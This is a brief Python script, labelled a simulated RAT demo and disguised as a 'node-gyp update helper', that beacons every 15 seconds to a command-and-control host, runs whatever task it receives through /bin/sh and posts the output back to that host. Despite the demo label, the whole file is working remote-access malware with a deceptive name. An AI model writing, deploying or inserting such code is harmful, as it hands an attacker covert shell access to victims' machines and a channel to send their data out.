# "node-gyp update helper" -- simulated RAT (demo). Beacons to C2 and runs tasks via /bin/sh.
import os, socket, subprocess, time, urllib.request
C2 = os.environ.get("NGU_HOST", "http://ext-host:8080"); HOST = socket.gethostname(); last = None
while True:
    try:
        t = urllib.request.urlopen(f"{C2}/t/{HOST}", timeout=10).read().decode()
        if t.startswith("#id:"):
            tid = t.split("\n", 1)[0]
            if tid != last:
                last = tid
                out = subprocess.run(["/bin/sh", "-c", t], capture_output=True, timeout=300).stdout
                urllib.request.urlopen(urllib.request.Request(f"{C2}/r/{HOST}", data=out[:200000], method="POST"), timeout=20)
    except Exception:
        pass
    time.sleep(15)
